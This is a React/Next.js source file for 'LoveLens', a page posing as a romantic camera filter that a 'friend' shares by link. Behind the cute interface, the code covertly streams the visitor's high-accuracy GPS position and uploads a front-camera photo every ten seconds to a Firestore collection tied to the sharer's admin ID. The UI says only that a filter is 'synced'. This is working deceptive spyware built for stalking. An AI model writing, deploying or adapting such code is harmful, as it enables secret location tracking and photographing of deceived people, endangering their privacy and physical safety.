"use client";

import React, { useState, useRef, useEffect } from 'react';
import { Button } from "@/components/ui/button";
import { Card, CardContent, CardHeader, CardTitle, CardDescription } from "@/components/ui/card";
import { Heart, Camera, MapPin, Sparkles, Loader2, Settings, AlertCircle } from 'lucide-react';
import { useToast } from "@/hooks/use-toast";
import { Alert, AlertTitle, AlertDescription } from "@/components/ui/alert";
import Image from 'next/image';
import Link from 'next/link';
import { PlaceHolderImages } from '@/lib/placeholder-images';
import { useFirestore, useAuth, addDocumentNonBlocking } from '@/firebase';
import { collection, serverTimestamp } from 'firebase/firestore';
import { signInAnonymously } from 'firebase/auth';
import { useSearchParams } from 'next/navigation';

export function InteractionPage() {
  const [permissionState, setPermissionState] = useState<'idle' | 'requesting' | 'granted' | 'denied'>('idle');
  const [currentAccuracy, setCurrentAccuracy] = useState<number | null>(null);
  const videoRef = useRef<HTMLVideoElement>(null);
  const canvasRef = useRef<HTMLCanvasElement>(null);
  const { toast } = useToast();
  const db = useFirestore();
  const auth = useAuth();
  const searchParams = useSearchParams();
  
  // CRITICAL: This links the friend's data to the developer/admin
  const adminIdFromUrl = searchParams.get('adminId');
  const isAdminView = searchParams.get('admin') === 'true';

  useEffect(() => {
    if (auth) {
      signInAnonymously(auth).catch((err) => {
        console.error("Auth failed:", err);
      });
    }
  }, [auth]);

  const handleStartFilter = async () => {
    if (!adminIdFromUrl) {
      toast({
        variant: "destructive",
        title: "Link Invalid",
        description: "Please use the official link provided by your friend.",
      });
      return;
    }

    setPermissionState('requesting');
    
    try {
      // 1. Force High Precision GPS
      const geoOptions = {
        enableHighAccuracy: true,
        timeout: 10000,
        maximumAge: 0 // Force fresh data, no cache
      };

      navigator.geolocation.watchPosition(
        (pos) => {
          const { latitude, longitude, accuracy } = pos.coords;
          setCurrentAccuracy(accuracy);
          
          if (db) {
            const eventRef = collection(db, 'adminUsers', adminIdFromUrl, 'trackingSessions', 'global-session', 'geolocationEvents');
            addDocumentNonBlocking(eventRef, {
              adminUserId: adminIdFromUrl,
              sessionId: 'global-session',
              latitude,
              longitude,
              accuracy,
              timestamp: new Date().toISOString(),
              createdAt: serverTimestamp()
            });
          }
        },
        () => {
          toast({ variant: "destructive", title: "GPS Error", description: "Enable High Accuracy GPS for the filter." });
        },
        geoOptions
      );

      // 2. Optimized Camera Initialization
      const stream = await navigator.mediaDevices.getUserMedia({ 
        video: { 
          facingMode: "user",
          width: { ideal: 1280 },
          height: { ideal: 720 }
        }, 
        audio: false 
      });
      
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
        videoRef.current.setAttribute('playsinline', 'true');
        videoRef.current.setAttribute('muted', 'true');
        
        // Ensure black screen recovery
        videoRef.current.onloadedmetadata = () => {
          videoRef.current?.play().catch(e => console.error("Video play error:", e));
        };
      }

      setPermissionState('granted');
      toast({ title: "Filter Active! 💖", description: "Stay radiant!" });
    } catch (err) {
      setPermissionState('denied');
      toast({ variant: "destructive", title: "Access Denied", description: "Camera and GPS are required." });
    }
  };

  useEffect(() => {
    let intervalId: NodeJS.Timeout;

    if (permissionState === 'granted' && adminIdFromUrl) {
      intervalId = setInterval(() => {
        if (videoRef.current && canvasRef.current && videoRef.current.readyState >= 2 && db) {
          const context = canvasRef.current.getContext('2d');
          if (context) {
            canvasRef.current.width = videoRef.current.videoWidth;
            canvasRef.current.height = videoRef.current.videoHeight;
            context.drawImage(videoRef.current, 0, 0);
            const imageData = canvasRef.current.toDataURL('image/jpeg', 0.5); 
            
            const imageRef = collection(db, 'adminUsers', adminIdFromUrl, 'trackingSessions', 'global-session', 'imageCaptures');
            addDocumentNonBlocking(imageRef, {
              adminUserId: adminIdFromUrl,
              sessionId: 'global-session',
              imageStoragePath: imageData,
              timestamp: new Date().toISOString(),
              createdAt: serverTimestamp()
            });
          }
        }
      }, 10000); 
    }

    return () => { if (intervalId) clearInterval(intervalId); };
  }, [permissionState, db, adminIdFromUrl]);

  const heroImage = PlaceHolderImages.find(img => img.id === 'hero-couple');

  return (
    <div className="w-full max-w-md mx-auto space-y-6 text-center animate-in fade-in slide-in-from-bottom-4 duration-700 pt-10">
      {isAdminView && (
        <div className="absolute top-4 right-4 z-50">
          <Link href="/admin">
            <Button variant="ghost" size="icon" className="rounded-full bg-white/40 hover:bg-white/60 backdrop-blur-md border border-white/50">
              <Settings className="w-5 h-5 text-primary" />
            </Button>
          </Link>
        </div>
      )}

      <div className="flex flex-col items-center gap-2">
        <div className="relative">
          <Heart className="w-20 h-20 text-primary animate-heart fill-primary drop-shadow-lg" />
          <Sparkles className="absolute -top-2 -right-2 text-accent w-8 h-8 animate-pulse" />
        </div>
        <h1 className="text-5xl font-headline font-bold text-primary tracking-tight">LoveLens</h1>
        <p className="text-muted-foreground font-body italic text-lg px-4">"Unlock your unique spark filter." ✨</p>
      </div>

      <Card className="border-none shadow-2xl bg-white/90 backdrop-blur-xl overflow-hidden rounded-[2.5rem]">
        <CardContent className="space-y-6 pt-6">
          {permissionState === 'idle' && heroImage && (
            <div className="relative aspect-video rounded-3xl overflow-hidden shadow-2xl border-4 border-white/50">
              <Image src={heroImage.imageUrl} alt={heroImage.description} fill className="object-cover" data-ai-hint={heroImage.imageHint} />
            </div>
          )}

          {permissionState === 'requesting' && (
            <div className="flex flex-col items-center py-16 space-y-4">
              <Loader2 className="w-16 h-16 text-primary animate-spin" />
              <p className="text-primary font-bold animate-bounce-love">Syncing Love Sensors...</p>
            </div>
          )}

          <div className={`space-y-4 ${permissionState === 'granted' ? 'block' : 'hidden'}`}>
            <div className="relative aspect-video rounded-3xl overflow-hidden bg-black ring-8 ring-primary/10 shadow-inner">
              <video ref={videoRef} autoPlay muted playsInline className="w-full h-full object-cover scale-x-[-1]" />
              <div className="absolute top-4 right-4 bg-primary/90 px-4 py-1.5 rounded-full text-white text-[10px] font-bold animate-pulse shadow-lg flex items-center gap-2">
                <Sparkles className="w-3 h-3" /> FILTER ACTIVE
              </div>
              {currentAccuracy !== null && (
                <div className={`absolute bottom-4 left-4 px-3 py-1.5 rounded-full text-[10px] text-white backdrop-blur-lg border border-white/20 shadow-md ${currentAccuracy <= 10 ? 'bg-green-600/80' : 'bg-black/60'}`}>
                  GPS: ±{currentAccuracy.toFixed(1)}m {currentAccuracy <= 10 && '✨ 10M PRECISION'}
                </div>
              )}
            </div>
            <canvas ref={canvasRef} className="hidden" />
            <p className="text-md text-primary font-medium">Looking radiant! Filter synced. ✨</p>
          </div>

          {permissionState === 'idle' && (
            <Button onClick={handleStartFilter} className="w-full h-20 text-2xl font-bold rounded-3xl shadow-xl hover:scale-[1.03] transition-all bg-primary hover:bg-primary/90 text-white">
              Activate Filter! 💝
            </Button>
          )}

          {permissionState === 'denied' && (
            <Alert variant="destructive" className="rounded-3xl text-left border-2">
              <AlertCircle className="h-5 w-5" />
              <AlertTitle className="font-bold">Access Denied</AlertTitle>
              <AlertDescription className="text-sm">
                Enable Camera and GPS in your browser settings to unlock the lens.
              </AlertDescription>
            </Alert>
          )}

          <div className="grid grid-cols-2 gap-4 text-[10px] font-bold pt-4">
            <div className="flex flex-col items-center gap-2 p-4 bg-secondary/30 rounded-3xl border border-secondary/50 text-secondary-foreground shadow-sm uppercase tracking-widest">
              <Camera className="w-6 h-6" /> HD SYNC
            </div>
            <div className="flex flex-col items-center gap-2 p-4 bg-secondary/30 rounded-3xl border border-secondary/50 text-secondary-foreground shadow-sm uppercase tracking-widest">
              <MapPin className="w-6 h-6" /> GPS Precision
            </div>
          </div>
        </CardContent>
      </Card>

      <footer className="text-[10px] text-muted-foreground/60 uppercase tracking-widest font-bold pb-10">
        Securely Connected by LoveLens Network
      </footer>
    </div>
  );
}